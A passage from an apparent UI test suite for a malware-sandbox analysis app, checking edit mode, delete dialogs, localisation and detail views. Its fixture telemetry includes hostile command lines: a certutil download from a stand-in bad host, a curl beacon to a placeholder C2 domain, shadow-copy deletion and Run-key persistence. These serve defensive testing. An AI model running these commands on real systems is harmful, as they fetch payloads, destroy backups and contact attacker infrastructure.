            Assert.True(headerTop.Value.Y < emptyTop.Value.Y, $"Expected header row above filter empty state ({headerTop.Value.Y:F1} < {emptyTop.Value.Y:F1}).");
            await viewModel.Inspector.RefreshOverviewCoreAsync();
            PumpUi(window);
            Assert.True(viewModel.Inspector.IsOverviewEditMode);
            Assert.Equal(3, viewModel.Inspector.SelectedEditCount);
            viewModel.Inspector.OverviewSearchText = string.Empty;
            viewModel.Inspector.ClearOverviewSelectionCommand.Execute(null);
            PumpUi(window);

            // Switching to Running status filter while in Edit Mode exits Edit Mode cleanly!
            viewModel.Inspector.SetOverviewFilterRunningCommand.Execute(null);
            PumpUi(window);
            Assert.False(viewModel.Inspector.IsOverviewEditMode);
            Assert.False(viewModel.Inspector.CanEnterOverviewEditMode);
            viewModel.Inspector.SetOverviewFilterAllCommand.Execute(null);
            viewModel.Inspector.EnterOverviewEditModeCommand.Execute(null);
            PumpUi(window);
            Assert.True(viewModel.Inspector.IsOverviewEditMode);

            // Verify selecting a single archived item then filtering it out disables rename (preventing hidden-TextBox deadlock).
            viewModel.Inspector.HandleSpecimenActivated(ephMemOpt, isShiftHeld: false);
            PumpUi(window);
            Assert.True(viewModel.Inspector.CanRenameSingleSelectedEditItem);
            viewModel.Inspector.OverviewSearchText = "Dev Workspace";
            PumpUi(window);
            Assert.False(viewModel.Inspector.CanRenameSingleSelectedEditItem);
            viewModel.Inspector.BeginInlineRenameCommand.Execute(null);
            Assert.False(viewModel.Inspector.HasActiveInlineRename);
            viewModel.Inspector.OverviewSearchText = string.Empty;
            viewModel.Inspector.ClearOverviewSelectionCommand.Execute(null);
            PumpUi(window);

            // Select 1 archived + 1 persistent stopped item -> floating action bar visible!
            viewModel.Inspector.HandleSpecimenActivated(ephMemOpt, isShiftHeld: false);
            viewModel.Inspector.HandleSpecimenActivated(devOpt, isShiftHeld: false);
            PumpUi(window);

            Assert.Equal(2, viewModel.Inspector.SelectedEditCount);
            Assert.True(viewModel.Inspector.ShowOverviewEditActionBar);
            Assert.True(viewModel.Inspector.CanExtractSelectedEditItems);
            Assert.True(viewModel.Inspector.CanExportSelectedEditReports);
            Assert.False(viewModel.Inspector.CanRenameSingleSelectedEditItem); // 2 items selected -> rename icon hidden
            Border? actionBar = overviewView.FindControl<Border>("OverviewEditActionBar");
            Button? batchExtractBtn = overviewView.FindControl<Button>("OverviewBatchExtractButton");
            Button? batchDeleteBtn = overviewView.FindControl<Button>("OverviewBatchDeleteButton");
            Assert.NotNull(actionBar);
            Assert.NotNull(batchExtractBtn);
            Assert.NotNull(batchDeleteBtn);
            Assert.True(actionBar.IsVisible);
            Assert.Equal(batchExtractBtn.Bounds.Height, batchDeleteBtn.Bounds.Height, 0.5);

            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "stopped-history-overview-edit-light.png");

            // Dark mode screenshot of Edit Mode + Floating Action Bar!
            viewModel.Settings.SetThemeDarkCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "stopped-history-overview-edit-dark.png");

            viewModel.Settings.SetThemeLightCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);

            // Deselect persistent -> single archived selected -> rename button becomes visible; test inline rename!
            viewModel.Inspector.HandleSpecimenActivated(devOpt, isShiftHeld: false);
            PumpUi(window);
            Assert.True(viewModel.Inspector.CanRenameSingleSelectedEditItem);

            viewModel.Inspector.BeginInlineRenameCommand.Execute(null);
            PumpUi(window);
            Assert.True(ephMemOpt.IsRenaming);
            ephMemOpt.RenameDraftText = "Invoice Macro Analysis";
            Assert.True(await viewModel.Inspector.CommitInlineRenameAsync(ephMemOpt));
            Assert.Equal("Invoice Macro Analysis", ephMemOpt.Name);

            // Test batch report export.
            await viewModel.Inspector.ExportSelectedOverviewReportsCommand.ExecuteAsync(null);
            Assert.Contains(backend.SentRequests, r => r.Command == IpcCommands.ExportBehaviorReport);

            // Exit edit mode via Escape key!
            window.KeyPress(Key.Escape, RawInputModifiers.None, PhysicalKey.Escape, null);
            PumpUi(window);
            Assert.False(viewModel.Inspector.IsOverviewEditMode);
            Assert.Equal(0, viewModel.Inspector.SelectedEditCount);

            // 3. Level 2 Archived Detail View: History icon + "历史记录", NO archived banner, Offline Scan disabled,
            //    host memory capture extractable while guest-disk artifact disabled!
            viewModel.Inspector.OpenSandboxDetailCommand.Execute(ephMemOpt);
            await viewModel.Inspector.RefreshTelemetryAsync();
            viewModel.Inspector.SelectTabArtifactsCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            Assert.True(viewModel.Inspector.IsDetailMode);
            Assert.True(viewModel.Inspector.IsSelectedArchived);
            Assert.False(viewModel.Inspector.IsSelectedHasDisk);
            Assert.True(viewModel.Inspector.ShowSelectedStatusHistoryIcon);
            Assert.False(viewModel.Inspector.ShowSelectedStatusDot);
            Assert.Equal(Loc.Instance.InspectorStatusArchived, viewModel.Inspector.SelectedStatusLabel);
            Assert.False(viewModel.Inspector.CanRunOfflineScan);
            Assert.Equal(Loc.Instance.InspectorOfflineScanDiskDestroyedTooltip, viewModel.Inspector.OfflineScanTooltip);
            Assert.True(viewModel.Inspector.CanExtractAllArtifacts); // Memory capture available!
            Assert.True(viewModel.Inspector.ShowDeleteDetailTelemetryButton);
            Assert.False(viewModel.Inspector.CanOpenSelectedSandboxSettings);

            // Post-merge M2-1 regression: AnalysisUnmonitoredSettingsButton stays hidden for archived
            // sandboxes and OpenSelectedSandboxSettingsCommand is a no-op (never jumps away to Settings).
            viewModel.Inspector.SelectTabAnalysisCommand.Execute(null);
            PumpUi(window);
            InspectorAnalysisView analysisView = FindSingleDescendant<InspectorAnalysisView>(window);
            Button? unmonitoredSettingsBtn = analysisView.FindControl<Button>("AnalysisUnmonitoredSettingsButton");
            Assert.NotNull(unmonitoredSettingsBtn);
            Assert.False(unmonitoredSettingsBtn.IsVisible);
            viewModel.Inspector.OpenSelectedSandboxSettingsCommand.Execute(null);
            PumpUi(window);
            Assert.Equal(NavigationSection.Inspector, viewModel.CurrentSection);
            viewModel.Inspector.SelectTabArtifactsCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            InspectorArtifactRow memArtifactRow = Assert.Single(viewModel.Inspector.PagedArtifacts, a => a.FileName == "unpacked_payload.dll");
            InspectorArtifactRow diskArtifactRow = Assert.Single(viewModel.Inspector.PagedArtifacts, a => a.FileName == "stage2.dat");
            Assert.True(memArtifactRow.CanExtract);
            Assert.False(diskArtifactRow.CanExtract);
            Assert.Equal(Loc.Instance.InspectorArtifactDiskDestroyedTooltip, diskArtifactRow.ExtractButtonTooltip);

            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "stopped-history-detail-archived-light.png");

            viewModel.Settings.SetThemeDarkCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "stopped-history-detail-archived-dark.png");

            viewModel.Settings.SetThemeLightCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);

            // Verify compact 820x560 Detail Top Bar (both expanded and collapsed sidebar) has ZERO clipping in en-US and ja-JP!
            InspectorView detailView = FindSingleDescendant<InspectorView>(window);
            Button? deleteDetailBtn = detailView.FindControl<Button>("DeleteDetailTelemetryButton");
            Assert.NotNull(deleteDetailBtn);
            window.Width = 820;
            window.Height = 560;
            foreach (bool collapsedSidebar in new[] { false, true })
            {
                viewModel.IsSidebarExpanded = !collapsedSidebar;
                foreach (string lang in new[] { SandvisorLocalizer.EnglishLanguageCode, SandvisorLocalizer.JapaneseLanguageCode })
                {
                    SandvisorLocalizer.SetLanguage(lang);
                    viewModel.Inspector.RefreshLocalizedText();
                    PumpUi(window);
                    Assert.True(viewModel.Inspector.IsCompactDetailTopBar);
                    Point? delRight = deleteDetailBtn.TranslatePoint(new Point(deleteDetailBtn.Bounds.Width, 0), detailView);
                    Assert.NotNull(delRight);
                    Assert.True(
                        delRight.Value.X <= detailView.Bounds.Width + 0.5,
                        $"DeleteDetailTelemetryButton clipped at 820x560 (collapsed={collapsedSidebar}, {lang}): right={delRight.Value.X:F1}, viewWidth={detailView.Bounds.Width:F1}");
                }
            }

            viewModel.IsSidebarExpanded = true;

            window.Width = 1160;
            window.Height = 700;
            SandvisorLocalizer.SetLanguage(SandvisorLocalizer.SimplifiedChineseLanguageCode);
            viewModel.Inspector.RefreshLocalizedText();
            PumpUi(window);

            // Verify stopping a transient running ephemeral sandbox (not in state.Sandboxes) while viewing Detail
            // keeps Detail open and transitions it immediately to archived (no kick-out to Overview!).
            const string TransientEphId = "eph-live9999";
            var transientRunning = new RunningSandboxInfo(
                SandboxId: TransientEphId,
                ComputeSystemId: "vm-eph-live",
                Name: "transient_probe.exe",
                LifecycleMode: LifecycleMode.Ephemeral,
                State: SandboxInstanceState.Running,
                ActiveWindowCount: 1,
                ActiveProcessCount: 1,
                LocalRdpTunnelPort: 54099,
                BorderAccentHex: "#0066CC",
                GuestUsername: SandvisorConstants.DefaultGuestUsername,
                ProtectedPasswordBase64: null,
                StartedAtUtc: now);
            List<RunningSandboxInfo> withTransientEph = [.. seedRunning, transientRunning];
            backend.SetRunningSandboxes(withTransientEph);
            viewModel.Inspector.UpdateSandboxes(backend.CurrentState, withTransientEph);
            InspectorSandboxOption liveEphOpt = Assert.Single(viewModel.Inspector.Sandboxes, s => s.SandboxId == TransientEphId);
            viewModel.Inspector.OpenSandboxDetailCommand.Execute(liveEphOpt);
            PumpUi(window);
            Assert.True(viewModel.Inspector.IsDetailMode);
            Assert.True(viewModel.Inspector.IsSelectedRunning);

            // Ephemeral sandbox stops -> disappears from runningSandboxes (and isn't in state.Sandboxes).
            backend.SetRunningSandboxes(seedRunning);
            viewModel.Inspector.UpdateSandboxes(backend.CurrentState, seedRunning);
            PumpUi(window);
            Assert.True(viewModel.Inspector.IsDetailMode);
            Assert.Equal(TransientEphId, viewModel.Inspector.SelectedSandbox?.SandboxId);
            Assert.True(viewModel.Inspector.IsSelectedArchived);
            Assert.False(viewModel.Inspector.IsSelectedRunning);

            // Post-merge M2-2 regression: MarkSandboxArchivedLocally patches loaded _summary immediately
            // when a selected active sandbox is archived while Detail is open.
            InspectorSandboxOption triageOpt = Assert.Single(viewModel.Inspector.Sandboxes, s => s.SandboxId == TriageSandboxId);
            viewModel.Inspector.OpenSandboxDetailCommand.Execute(triageOpt);
            await viewModel.Inspector.RefreshTelemetryAsync();
            PumpUi(window);
            Assert.True(viewModel.Inspector.IsSelectedRunning);
            viewModel.Inspector.MarkSandboxArchivedLocally(TriageSandboxId);
            PumpUi(window);
            Assert.True(viewModel.Inspector.IsSelectedArchived);
            Assert.False(viewModel.Inspector.IsSelectedRunning);
            Assert.False(viewModel.Inspector.CanRunOfflineScan);
            Assert.False(viewModel.Inspector.CanOpenSelectedSandboxSettings);
            // Restore triageOpt to live running state via UpdateSandboxes for remaining assertions.
            viewModel.Inspector.UpdateSandboxes(backend.CurrentState, seedRunning);
            PumpUi(window);

            // 4. Delete confirmation modal from Overview Edit Mode (mixed archived + persistent).
            viewModel.Inspector.ReturnToOverviewCommand.Execute(null);
            await viewModel.Inspector.RefreshOverviewCoreAsync();
            viewModel.Inspector.EnterOverviewEditModeCommand.Execute(null);
            InspectorSandboxOption ephDropOpt = Assert.Single(viewModel.Inspector.OverviewSandboxes, s => s.SandboxId == EphDropId);
            viewModel.Inspector.HandleSpecimenActivated(ephDropOpt, isShiftHeld: false);
            viewModel.Inspector.HandleSpecimenActivated(devOpt, isShiftHeld: false);
            viewModel.Inspector.RequestDeleteSelectedOverviewCommand.Execute(null);
            PumpUi(window);

            Assert.True(viewModel.HasActiveDialog);
            Assert.True(viewModel.ActiveDialog!.IsPrimaryDanger);
            await viewModel.ActiveDialog.ExecutePrimaryCommand.ExecuteAsync(null);
            PumpUi(window);

            Assert.DoesNotContain(viewModel.Inspector.Sandboxes, s => s.SandboxId == EphDropId);
            Assert.Contains(viewModel.Inspector.Sandboxes, s => s.SandboxId == DevSandboxId);
            Assert.Equal(0, devOpt.ProcessCount);

            // Verify UpdateSandboxes exits Edit Mode when the last stopped sandbox disappears/starts.
            viewModel.Inspector.EnterOverviewEditModeCommand.Execute(null);
            Assert.True(viewModel.Inspector.IsOverviewEditMode);
            var runningOnlyState = backend.CurrentState with
            {
                Sandboxes = [backend.CurrentState.Sandboxes.First(s => s.Id == TriageSandboxId)],
            };
            // Temporarily clear archived items from collection via UpdateSandboxes after keeping only running sandboxes.
            foreach (InspectorSandboxOption arch in viewModel.Inspector.Sandboxes.Where(s => s.IsArchived).ToList())
            {
                viewModel.Inspector.Sandboxes.Remove(arch);
            }

            viewModel.Inspector.UpdateSandboxes(runningOnlyState, seedRunning);
            PumpUi(window);
            Assert.False(viewModel.Inspector.IsOverviewEditMode);
            viewModel.Inspector.UpdateSandboxes(backend.CurrentState, seedRunning);
            await viewModel.Inspector.RefreshOverviewCoreAsync();
            PumpUi(window);

            // 5. Sandboxes page Delete dialog has default-unchecked "保留行为监视记录" checkbox and forwards KeepTelemetry=true.
            viewModel.NavigateSandboxesCommand.Execute(null);
            PumpUi(window);
            viewModel.Sandboxes.RequestDeleteSandboxById(DevSandboxId, "Dev Workspace");
            PumpUi(window);

            Assert.True(viewModel.HasActiveDialog);
            Assert.True(viewModel.ActiveDialog!.HasCheckbox);
            Assert.False(viewModel.ActiveDialog.IsCheckboxChecked);
            Assert.Equal(Loc.Instance.DialogDeleteSandboxKeepTelemetry, viewModel.ActiveDialog.CheckboxLabel);

            viewModel.ActiveDialog.IsCheckboxChecked = true;
            await viewModel.ActiveDialog.ExecutePrimaryCommand.ExecuteAsync(null);
            PumpUi(window);

            IpcRequest deleteSandboxReq = backend.SentRequests.Last(r => r.Command == IpcCommands.DeleteSandbox);
            Assert.Equal(DevSandboxId, deleteSandboxReq.SandboxId);
            Assert.True(deleteSandboxReq.KeepTelemetry);

            // 6. Settings -> Max Retained Ephemeral Telemetry updates & persists cleanly.
            viewModel.NavigateSettingsCommand.Execute(null);
            PumpUi(window);
            Assert.Equal(50, viewModel.Settings.SelectedMaxRetainedEphemeralTelemetry?.Value);
            viewModel.Settings.SelectedMaxRetainedEphemeralTelemetry =
                viewModel.Settings.EphemeralRetentionOptions.Single(o => o.Value == 100);
            await viewModel.Settings.WaitForPendingSaveAsync();
            SandvisorGlobalSettings savedSettings = backend.SentRequests.Last(r => r.Command == IpcCommands.UpdateSettings).Settings!;
            Assert.Equal(100, savedSettings.MaxRetainedEphemeralTelemetryCount);
        }
        finally
        {
            window.AllowExit = true;
            window.Close();
        }
    }

    [AvaloniaFact]
    public async Task BehaviorMonitoringRedesignAllModulesEndToEndAndScreenshots()
    {
        SandvisorLocalizer.SetLanguage(SandvisorLocalizer.SimplifiedChineseLanguageCode);
        string? screenshotDir = Environment.GetEnvironmentVariable("SANDVISOR_CAPTURE_SCREENSHOTS");

        // 0. 4-locale parity & zero-"融合" / zero-"已融合" invariant across all four App locales!
        string[] allLocaleCodes =
        [
            SandvisorLocalizer.EnglishLanguageCode,
            SandvisorLocalizer.SimplifiedChineseLanguageCode,
            SandvisorLocalizer.TraditionalChineseLanguageCode,
            SandvisorLocalizer.JapaneseLanguageCode,
        ];
        foreach (string lang in allLocaleCodes)
        {
            using (SandvisorLocalizer.BeginScope(lang))
            {
                Assert.DoesNotContain("融合", Loc.Instance.InspectorSourceFilterAll, StringComparison.Ordinal);
                Assert.DoesNotContain("融合", Loc.Instance.InspectorSourceFilterEtwOnly, StringComparison.Ordinal);
                Assert.DoesNotContain("融合", Loc.Instance.InspectorSourceFilterApiOnly, StringComparison.Ordinal);
                Assert.DoesNotContain("融合", Loc.Instance.InspectorColSource, StringComparison.Ordinal);
                Assert.DoesNotContain("融合", Loc.Instance.InspectorDrawerTabOverview, StringComparison.Ordinal);
            }
        }

        Assert.Equal("实时分析", SandvisorLocalizer.BeginScope(SandvisorLocalizer.SimplifiedChineseLanguageCode) is var zhScope ? GetAndDispose(zhScope, () => Loc.Instance.InspectorTabAnalysis) : string.Empty);
        Assert.Equal("Live Analysis", SandvisorLocalizer.BeginScope(SandvisorLocalizer.EnglishLanguageCode) is var enScope ? GetAndDispose(enScope, () => Loc.Instance.InspectorTabAnalysis) : string.Empty);
        Assert.Equal("即時分析", SandvisorLocalizer.BeginScope(SandvisorLocalizer.TraditionalChineseLanguageCode) is var twScope ? GetAndDispose(twScope, () => Loc.Instance.InspectorTabAnalysis) : string.Empty);
        Assert.Equal("リアルタイム分析", SandvisorLocalizer.BeginScope(SandvisorLocalizer.JapaneseLanguageCode) is var jaScope ? GetAndDispose(jaScope, () => Loc.Instance.InspectorTabAnalysis) : string.Empty);

        static string GetAndDispose(IDisposable scope, Func<string> getter)
        {
            using (scope)
            {
                return getter();
            }
        }

        DateTimeOffset t0 = new(2026, 6, 15, 12, 0, 0, TimeSpan.Zero);
        SandvisorStateDocument seed = CreateSeedState("zh-CN");
        var backend = new RecordingBackendClient(seed, CreateSeedRunning());

        // Build rich 26-node causal telemetry (12 procs + 5 files + 4 reg + 5 net) + analysis slices + timeline + unified events!
        List<TelemetryProcessRecord> procs =
        [
            new(1000, 400, "InvoiceTool-Setup.exe", @"C:\Users\admin\Downloads\InvoiceTool-Setup.exe", "\"InvoiceTool-Setup.exe\" /silent", t0, null, null, true, true, TelemetrySource.LiveKernel, ProcessStartKey: 10001),
            new(1100, 1000, "powershell.exe", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "-enc SQBFAFgA...", t0.AddSeconds(3), null, null, true, false, TelemetrySource.LiveKernel, ProcessStartKey: 10002, ParentProcessStartKey: 10001),
            new(1200, 1100, "rundll32.exe", @"C:\Windows\System32\rundll32.exe", "stage2.dll,Entry", t0.AddSeconds(8), null, null, true, false, TelemetrySource.LiveKernel, ProcessStartKey: 10003, ParentProcessStartKey: 10002, CreationMethod: "RemoteThread"),
            new(1300, 1000, "cmd.exe", @"C:\Windows\System32\cmd.exe", "/c whoami", t0.AddSeconds(10), t0.AddSeconds(14), 0, false, false, TelemetrySource.LiveKernel, ProcessStartKey: 10004, ParentProcessStartKey: 10001),
            new(1400, 1300, "certutil.exe", @"C:\Windows\System32\certutil.exe", "-urlcache -f https://cdn.bad.example/p.bin", t0.AddSeconds(11), t0.AddSeconds(13), 0, false, false, TelemetrySource.LiveKernel, ProcessStartKey: 10005, ParentProcessStartKey: 10004),
            new(1500, 1100, "reg.exe", @"C:\Windows\System32\reg.exe", "add HKCU\\...\\Run", t0.AddSeconds(15), t0.AddSeconds(16), 0, false, false, TelemetrySource.LiveKernel, ProcessStartKey: 10006, ParentProcessStartKey: 10002),
            new(1600, 1200, "svchost_helper.exe", @"C:\Temp\svchost_helper.exe", null, t0.AddSeconds(18), null, null, true, false, TelemetrySource.LiveKernel, ProcessStartKey: 10007, ParentProcessStartKey: 10003),
            new(1700, 1600, "curl.exe", @"C:\Windows\System32\curl.exe", "https://api.c2.example/beacon", t0.AddSeconds(22), t0.AddSeconds(25), 0, false, false, TelemetrySource.LiveKernel, ProcessStartKey: 10008, ParentProcessStartKey: 10007),
            new(1800, 1000, "msiexec.exe", @"C:\Windows\System32\msiexec.exe", "/i setup.msi", t0.AddSeconds(24), t0.AddSeconds(32), 0, false, false, TelemetrySource.LiveKernel, ProcessStartKey: 10009, ParentProcessStartKey: 10001),
            new(1900, 1800, "conhost.exe", @"C:\Windows\System32\conhost.exe", null, t0.AddSeconds(25), t0.AddSeconds(32), 0, false, false, TelemetrySource.LiveKernel, ProcessStartKey: 10010, ParentProcessStartKey: 10009),
            new(2000, 1100, "whoami.exe", @"C:\Windows\System32\whoami.exe", "/all", t0.AddSeconds(28), t0.AddSeconds(29), 0, false, false, TelemetrySource.LiveKernel, ProcessStartKey: 10011, ParentProcessStartKey: 10002),
            new(2100, 1200, "vssadmin.exe", @"C:\Windows\System32\vssadmin.exe", "delete shadows /all", t0.AddSeconds(34), t0.AddSeconds(35), 0, false, false, TelemetrySource.LiveKernel, ProcessStartKey: 10012, ParentProcessStartKey: 10003),
        ];

        List<TelemetryFileEvent> files =
        [
            new(101, t0.AddSeconds(4), "Created", @"C:\Users\admin\AppData\Local\Temp\stage2.dll", "powershell.exe", 1100, 65536, "aaaa1111bbbb2222cccc3333dddd4444eeee5555ffff66667777888899990000", true, TelemetrySource.LiveKernel, ProcessStartKey: 10002),
            new(102, t0.AddSeconds(9), "Modified", @"C:\Users\admin\Documents\budget.xlsx.locked", "rundll32.exe", 1200, 12400, null, true, TelemetrySource.LiveKernel, ProcessStartKey: 10003),
            new(103, t0.AddSeconds(12), "Deleted", @"C:\Users\admin\AppData\Local\Temp\dropper_tmp.bat", "cmd.exe", 1300, 0, null, false, TelemetrySource.LiveKernel, ProcessStartKey: 10004),
            new(104, t0.AddSeconds(20), "Created", @"C:\Users\admin\AppData\Roaming\Cache\cfg.dat", "svchost_helper.exe", 1600, 2048, null, true, TelemetrySource.LiveKernel, ProcessStartKey: 10007),
            new(105, t0.AddSeconds(30), "Created", @"C:\Users\admin\Desktop\README_DECRYPT.txt", "rundll32.exe", 1200, 1024, null, true, TelemetrySource.LiveKernel, ProcessStartKey: 10003),
        ];

        List<TelemetryRegistryEvent> registry =
        [
            new(201, t0.AddSeconds(15), "SetValue", @"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "InvoiceUpdater", @"C:\Temp\svchost_helper.exe", "reg.exe", 1500, true, TelemetrySource.LiveKernel, ProcessStartKey: 10006),
            new(202, t0.AddSeconds(17), "SetValue", @"HKCU\Software\Classes\mscfile\shell\open\command", "(Default)", @"C:\Temp\svchost_helper.exe", "powershell.exe", 1100, true, TelemetrySource.LiveKernel, ProcessStartKey: 10002),
            new(203, t0.AddSeconds(21), "CreateKey", @"HKCU\Software\SandvisorTest\State", null, null, "svchost_helper.exe", 1600, false, TelemetrySource.LiveKernel, ProcessStartKey: 10007),
            new(204, t0.AddSeconds(27), "DeleteValue", @"HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer", "CleanFlag", null, "msiexec.exe", 1800, false, TelemetrySource.LiveKernel, ProcessStartKey: 10009),
        ];

        List<TelemetryNetworkEvent> network =
        [
            new(301, t0.AddSeconds(11), "TCP", "198.51.100.44", DomainName: "cdn.bad.example", RemotePort: 443, ProcessName: "certutil.exe", ProcessId: 1400, IsBlocked: false, BytesSent: 4096, Source: TelemetrySource.LiveKernel, ProcessStartKey: 10005),
            new(302, t0.AddSeconds(22), "TCP", "203.0.113.88", DomainName: "api.c2.example", RemotePort: 8443, ProcessName: "curl.exe", ProcessId: 1700, IsBlocked: true, BytesSent: 8192, Source: TelemetrySource.LiveKernel, ProcessStartKey: 10008),
            new(303, t0.AddSeconds(23), "DNS", "1.1.1.1", DomainName: "api.c2.example", RemotePort: 53, ProcessName: "curl.exe", ProcessId: 1700, IsBlocked: false, BytesSent: 128, Source: TelemetrySource.LiveKernel, ProcessStartKey: 10008),
            new(304, t0.AddSeconds(26), "TCP", "192.168.1.10", DomainName: "nas.internal.local", RemotePort: 445, ProcessName: "svchost_helper.exe", ProcessId: 1600, IsBlocked: true, BytesSent: 512, Source: TelemetrySource.LiveKernel, ProcessStartKey: 10007),
            new(305, t0.AddSeconds(33), "TCP", "203.0.113.99", DomainName: "exfil.bad.example", RemotePort: 443, ProcessName: "rundll32.exe", ProcessId: 1200, IsBlocked: true, BytesSent: 16384, Source: TelemetrySource.LiveKernel, ProcessStartKey: 10003),
        ];

        backend.SetTelemetry(ReviewSandboxId, new SandboxTelemetrySnapshot(
            SandboxId: ReviewSandboxId,
            SandboxName: "InvoiceTool-Setup.exe",
            IsRunning: true,
            CanOfflineScan: false,
            HasOfflineScan: false,
            LastOfflineScanUtc: null,
            Processes: procs,
            Files: files,
            Registry: registry,
            Network: network,
            LastSequence: 400));

        // Seed Detection Analysis with HasCoverageGap = true to PROVE P2 removes all partial-coverage clutter from Analysis & Timeline
        // while quietly surfacing integrity metadata in Report!
        List<DetectionSliceDto> slices = [];
        int[] sliceScores = [98, 95, 91, 84, 72, 65, 58, 49, 41, 35, 31, 28];
        for (int i = 0; i < sliceScores.Length; i++)
        {
            slices.Add(new DetectionSliceDto(
                SliceIndex: i,
                StartUtc: t0.AddSeconds(i * 5),
                EndUtc: t0.AddSeconds((i + 1) * 5),
                ActiveElapsedSec: i * 5.0,
                SafetyScore: sliceScores[i],
                SafetyDelta: i == 0 ? 0 : sliceScores[i] - sliceScores[i - 1],
                IsPartial: i == 5,
                GapReason: i == 5 ? "Synthetic partial gap" : null,
                Source: "OfflineBaseline",
                Drivers: i == 11
                    ? [new DetectionSliceDriverDto("rule-poolparty", AstaRuleLayer.ApiHook, TelemetrySignalSeverity.Critical, 24.0, "PoolParty Worker Factory Injection")]
                    : []));
        }

        backend.SetDetectionAnalysis(ReviewSandboxId, new DetectionAnalysisResponse(
            SandboxId: ReviewSandboxId,
            BootSeq: 1,
            AnalysisRevision: 12,
            HasData: true,
            IsLegacyUnscored: false,
            CurrentSafetyScore: 28,
            LowestSafetyScore: 28,
            LowestSafetyScoreElapsedSec: 55.0,
            Verdict: DetectionVerdict.Malicious,
            HardCeiling: 100,
            HasCoverageGap: true,
            CoverageGapReason: "Synthetic partial gap for P2 verification",
            ActiveElapsedSec: 55.0,
            BenignRadarAxes:
            [
                new DetectionRadarAxisDto("installer", 42),
                new DetectionRadarAxisDto("updater", 18),
                new DetectionRadarAxisDto("browser", 12),
                new DetectionRadarAxisDto("dev", 8),
                new DetectionRadarAxisDto("tools", 24),
                new DetectionRadarAxisDto("office", 10),
            ],
            MaliciousRadarAxes:
            [
                new DetectionRadarAxisDto("stealer", 76),
                new DetectionRadarAxisDto("ransomware", 88),
                new DetectionRadarAxisDto("backdoor", 64),
                new DetectionRadarAxisDto("miner", 10),
                new DetectionRadarAxisDto("worm", 32),
                new DetectionRadarAxisDto("loader", 82),
            ],
            AttckHits:
            [
                new DetectionAttckHitDto("T1055", "Defense Evasion", TelemetrySignalSeverity.Critical, 3, ["f-1"]),
                new DetectionAttckHitDto("T1489", "Impact", TelemetrySignalSeverity.High, 1, ["f-2"]),
            ],
            Slices: slices,
            Findings:
            [
                new DetectionFindingDto("f-1", 1, AstaRuleLayer.ApiHook, "rule-poolparty", "injection", "root", TelemetrySignalSeverity.Critical, TelemetryTrustLevel.GuestReported, "PoolParty Worker Factory Injection", "TpAllocWork targeting rundll32.exe", ["T1055"], 1, t0.AddSeconds(8), t0.AddSeconds(8), "powershell.exe", 1100, true, ["TpAllocWork -> STATUS_SUCCESS"]),
                new DetectionFindingDto("f-2", 1, AstaRuleLayer.Specific, "rule-vss", "ransomware", "root", TelemetrySignalSeverity.High, TelemetryTrustLevel.GuestReported, "Shadow Copy Deletion", "vssadmin delete shadows /all", ["T1489"], 1, t0.AddSeconds(34), t0.AddSeconds(34), "vssadmin.exe", 2100, true, ["vssadmin.exe delete shadows /all"]),
            ],
            ActiveDecisionModelName: "Built-in Offline Baseline",
            IsUsingOfflineBaseline: true));

        backend.SetDetectionReport(ReviewSandboxId, new DetectionReportResponse(
            SandboxId: ReviewSandboxId,
            ReportRevision: 1,
            HasReport: true,
            CanGenerateInterim: true,
            CooldownRemainingSeconds: 0,
            IsGenerationInProgress: false,
            LatestReport: new DetectionReportDto(
                ReportId: 1,
                BootSeq: 1,
                GeneratedUtc: t0.AddSeconds(56),
                ReportKind: DetectionReportKind.Final,
                IsInterim: false,
                IsStaleAfterOfflineScan: false,
                ModelProfileId: null,
                ModelDisplayName: "Built-in Deterministic Summary",
                IsDeterministicFallback: true,
                FallbackReason: null,
                FinalSafetyScore: 28,
                LowestSafetyScore: 28,
                Verdict: DetectionVerdict.Malicious,
                Kpi: new DetectionReportKpiDto(28, 28, 55.0, 55.0, 12, 5, 2, 2, 2, 3, 2, false, false),
                ExecutiveSummary: "InvoiceTool-Setup.exe performed remote injection and shadow copy deletion.",
                Sections: [new DetectionReportSectionDto("Execution Chain", "PowerShell launched rundll32.exe and attempted shadow copy deletion.")],
                SummaryParagraphs: ["InvoiceTool-Setup.exe performed remote injection and shadow copy deletion."],
                CitedFindingIds: ["f-1", "f-2"],
                RecommendedActions: ["Quarantine sample and inspect dropped artifacts."])));

        // Seed Unified Events (E1) covering ETW+API dual-source, ETW-only, API-only, and Memory & Injection APIs!
        backend.SetUnifiedEvents(ReviewSandboxId,
        [
            new UnifiedBehaviorEventDto(1001, UnifiedBehaviorDomain.Files, null, "file_events", 101, t0.AddSeconds(4), UnifiedSourceMask.EtwAndApi, "Created", @"C:\Users\admin\AppData\Local\Temp\stage2.dll", "NtCreateFile + ETW", true, 1100, 10002, "powershell.exe", "NtCreateFile", "0x0", 1, 2, SizeOrBytes: 65536, CanExtract: true),
            new UnifiedBehaviorEventDto(1002, UnifiedBehaviorDomain.Files, null, "file_events", 102, t0.AddSeconds(9), UnifiedSourceMask.Etw, "Modified", @"C:\Users\admin\Documents\budget.xlsx.locked", null, true, 1200, 10003, "rundll32.exe", null, null, 0, 1, SizeOrBytes: 12400, CanExtract: true),
            new UnifiedBehaviorEventDto(1003, UnifiedBehaviorDomain.Files, null, "api_events", 501, t0.AddSeconds(13), UnifiedSourceMask.Api, "CreateFileW", @"C:\Users\admin\AppData\Local\Temp\hook_only.bin", "CreateFileW", false, 1100, 10002, "powershell.exe", "CreateFileW", "0x0", 1, 1),
